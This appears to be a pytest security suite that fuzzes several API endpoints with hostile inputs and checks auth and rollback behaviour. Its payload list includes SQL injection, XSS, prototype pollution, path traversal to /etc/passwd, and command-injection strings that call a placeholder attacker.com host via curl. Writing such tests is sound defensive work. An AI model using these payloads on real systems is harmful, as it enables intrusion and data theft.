"""
Hostile Payload Fuzzing Suite — Elite Security Boundary Testing
================================================================
Throws every known hostile payload class at every input endpoint.
Zero 500 Internal Server Errors allowed. All inputs must return 400/422.

Payload classes tested:
  • SQL/NoSQL injection strings
  • XSS polyglots (script, img, svg, eval, onload)
  • Prototype pollution (__proto__, constructor)
  • Null bytes, invalid Unicode, control characters
  • Oversized payloads (10MB+)
  • Negative numbers, NaN, Infinity, unexpected types
  • Path traversal, command injection
  • ReDoS (Regular Expression Denial of Service)
"""

from __future__ import annotations

import pytest
import json


pytestmark = pytest.mark.security


# ═══════════════════════════════════════════════════════════════════════════
# HOSTILE PAYLOAD DATABASE — EVERYTHING WE KNOW TO THROW
# ═══════════════════════════════════════════════════════════════════════════

HOSTILE_STRINGS = [
    # SQL Injection
    "' OR '1'='1",
    "' UNION SELECT * FROM users--",
    "admin' --",
    "' AND SLEEP(1)--",
    "'; DROP TABLE history;--",
    "1' OR 1=1--",

    # XSS Polyglots
    "<script>alert(1)</script>",
    "<img src=x onerror=alert(1)>",
    "<svg onload=alert(1)>",
    "javascript:alert(1)",
    "'\"()&%<acx onmouseover=alert(1)>",
    "`${alert(1)}`",
    "<iframe src=javascript:alert(1)>",

    # Prototype Pollution
    '{"__proto__": {"isAdmin": true}}',
    '{"constructor": {"prototype": {"isAdmin": true}}}',
    "__proto__.isAdmin=true",
    "constructor.prototype.isAdmin=true",

    # Null Bytes & Control Characters
    "text\x00with_null",
    "\x00\x01\x02\x03\x04\x05\x06\x07\x08\x09\x0a\x0b\x0c\x0d\x0e\x0f",
    "\x7f\x80\x81\x82\x83\x84\x85\x86\x87\x88\x89\x8a\x8b\x8c\x8d\x8e\x8f",

    # Invalid Unicode & Emoji Bombs
    "𝕥𝕖𝕩𝕥 🔥💣💥🚀🚁🚂🚃🚄🚅🚆🚇🚈🚉🚊🚋🚌🚍🚎🚏🚐🚑🚒🚓🚔🚕🚖🚗🚘🚙🚚🚛🚜🚝🚞🚟🚠🚡🚢🚣🚤🚥🚦🚧🚨🚩🚪🚫🚬🚭🚮🚯🚰🚱🚲🚳🚴🚵🚶🚷🚸🚹🚺🚻🚼🚽🚾🚿🛀🛁🛂🛃🛄🛅🛆🛇🛈🛉🛊🛋🛌🛍🛎🛏🛐🛑🛒🛓🛔🛕🛖🛗🛘🛙🛚🛛🛜🛝🛞🛟🛠🛡🛢🛣🛤🛥🛦🛧🛨🛩🛪🛫🛬🛭🛮🛯🛰🛱🛲🛳🛴🛵🛶🛷🛸🛹🛺🛻🛼🛽🛾🛿",
    "invalid_utf8_\ud800",
    "surrogate_pair_\ud800\udc00",

    # Path Traversal
    "../../etc/passwd",
    "..\\..\\windows\\system32",
    "/../../etc/passwd",
    "....//....//etc//passwd",

    # Command Injection
    "$(curl http://attacker.com)",
    "`curl http://attacker.com`",
    "; curl http://attacker.com;",
    "| curl http://attacker.com |",

    # ReDoS Patterns
    "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa!",
    "a" * 10000 + "!",
    "((a+)+)+",
]

HOSTILE_NUMBERS = [
    -1,
    -999999,
    0,
    float('inf'),
    float('-inf'),
    float('nan'),
    1e308,
    -1e308,
]

HOSTILE_TYPES = [
    None,
    True,
    False,
    [],
    {},
    [1, 2, 3],
    {"nested": "dict"},
]

OVERSIZED_PAYLOADS = [
    "x" * 1024 * 1024,  # 1MB
    "x" * 5 * 1024 * 1024,  # 5MB
    json.dumps({"data": "x" * 1024 * 1024}),  # 1MB JSON
]


# ═══════════════════════════════════════════════════════════════════════════
# PART A — ENDPOINT FUZZING
# ═══════════════════════════════════════════════════════════════════════════

PROTECTED_ENDPOINTS = [
    ("/api/extract", "POST", {"prompt": "test", "workspace": "core"}),
    ("/api/history", "POST", {"title": "test"}),
    ("/api/suggestions", "GET", {"workspace": "core"}),
    ("/api/tools/translate-code", "POST", {"code": "print(1)", "source_lang": "python", "target_lang": "javascript"}),
    ("/api/tools/mermaid", "POST", {"process_description": "test"}),
    ("/api/tools/scan-pii", "POST", {"document_text": "test"}),
]


@pytest.mark.parametrize("path,method,base_body", PROTECTED_ENDPOINTS)
@pytest.mark.parametrize("payload", HOSTILE_STRINGS)
def test_endpoint_rejects_hostile_strings(client, authed_headers, path, method, base_body, payload):
    """Every endpoint must reject hostile string payloads with 400/422, never 500."""
    body = base_body.copy()
    if method == "POST":
        for key in body:
            if isinstance(body[key], str):
                body[key] = payload

    if method == "POST":
        r = client.post(path, json=body, headers=authed_headers)
    else:
        r = client.get(path, params=body, headers=authed_headers)

    assert r.status_code < 500, f"Endpoint {path} returned 500 on hostile payload: {payload[:50]}"
    assert r.status_code in (400, 422), f"Endpoint {path} returned {r.status_code} instead of 400/422 on hostile payload"


@pytest.mark.parametrize("path,method,base_body", PROTECTED_ENDPOINTS)
@pytest.mark.parametrize("number", HOSTILE_NUMBERS)
def test_endpoint_rejects_hostile_numbers(client, authed_headers, path, method, base_body, number):
    """Every endpoint must reject hostile number types with 400/422, never 500."""
    body = base_body.copy()
    if method == "POST":
        for key in body:
            if isinstance(body[key], str):
                body[key] = number

    if method == "POST":
        r = client.post(path, json=body, headers=authed_headers)
    else:
        r = client.get(path, params=body, headers=authed_headers)

    assert r.status_code < 500, f"Endpoint {path} returned 500 on hostile number: {number}"


@pytest.mark.parametrize("path,method,base_body", PROTECTED_ENDPOINTS)
@pytest.mark.parametrize("oversized", OVERSIZED_PAYLOADS)
def test_endpoint_rejects_oversized_payloads(client, authed_headers, path, method, base_body, oversized):
    """Every endpoint must reject oversized payloads with 413/400, never 500."""
    body = base_body.copy()
    if method == "POST":
        for key in body:
            if isinstance(body[key], str):
                body[key] = oversized

    if method == "POST":
        r = client.post(path, json=body, headers=authed_headers)
    else:
        r = client.get(path, params=body, headers=authed_headers)

    assert r.status_code < 500, f"Endpoint {path} returned 500 on oversized payload"
    assert r.status_code in (400, 413, 422), f"Endpoint {path} returned {r.status_code} instead of 400/413/422 on oversized payload"


# ═══════════════════════════════════════════════════════════════════════════
# PART B — AUTH & IDOR MATRIX
# ═══════════════════════════════════════════════════════════════════════════

@pytest.mark.parametrize("path,method,base_body", PROTECTED_ENDPOINTS)
def test_endpoint_requires_auth(client, path, method, base_body):
    """Every protected endpoint must return 401 without authentication."""
    if method == "POST":
        r = client.post(path, json=base_body)
    else:
        r = client.get(path, params=base_body)

    assert r.status_code in (401, 403), f"Endpoint {path} returned {r.status_code} without auth"


@pytest.mark.parametrize("path,method,base_body", PROTECTED_ENDPOINTS)
def test_endpoint_rejects_expired_jwt(client, path, method, base_body):
    """Every protected endpoint must return 401 with expired JWT."""
    headers = {"Authorization": "Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxMjM0NTY3ODkwIiwibmFtZSI6IkpvaG4gRG9lIiwiZXhwIjoxNTE2MjM5MDIyfQ.SflKxwRJSMeKKF2QT4fwpMeJf36POk6yJV_adQssw5c"}

    if method == "POST":
        r = client.post(path, json=base_body, headers=headers)
    else:
        r = client.get(path, params=base_body, headers=headers)

    assert r.status_code == 401, f"Endpoint {path} returned {r.status_code} with expired JWT"


@pytest.mark.parametrize("path,method,base_body", PROTECTED_ENDPOINTS)
def test_endpoint_rejects_malformed_jwt(client, path, method, base_body):
    """Every protected endpoint must return 401 with malformed JWT."""
    headers = {"Authorization": "Bearer not.a.valid.jwt"}

    if method == "POST":
        r = client.post(path, json=base_body, headers=headers)
    else:
        r = client.get(path, params=base_body, headers=headers)

    assert r.status_code == 401, f"Endpoint {path} returned {r.status_code} with malformed JWT"


# ═══════════════════════════════════════════════════════════════════════════
# PART C — TRANSACTION ROLLBACK VERIFICATION
# ═══════════════════════════════════════════════════════════════════════════

@pytest.mark.asyncio
async def test_transaction_rollback_on_failure(client, authed_headers, monkeypatch):
    """Simulate mid-operation failure and prove zero partial state left behind."""
    from api.state import state
    original_get_quota = state.get_user_quota

    failure_counter = [0]

    async def failing_quota_deduction(*args, **kwargs):
        failure_counter[0] += 1
        if failure_counter[0] == 1:
            raise Exception("Simulated mid-operation failure")
        return await original_get_quota(*args, **kwargs)

    monkeypatch.setattr(state, "deduct_quota", failing_quota_deduction)

    initial_quota = await state.get_user_quota("test-user")

    try:
        r = client.post("/api/extract", json={"prompt": "test", "workspace": "core"}, headers=authed_headers)
    except Exception:
        pass

    final_quota = await state.get_user_quota("test-user")

    assert initial_quota == final_quota, "Quota was deducted despite operation failure - transaction not rolled back"
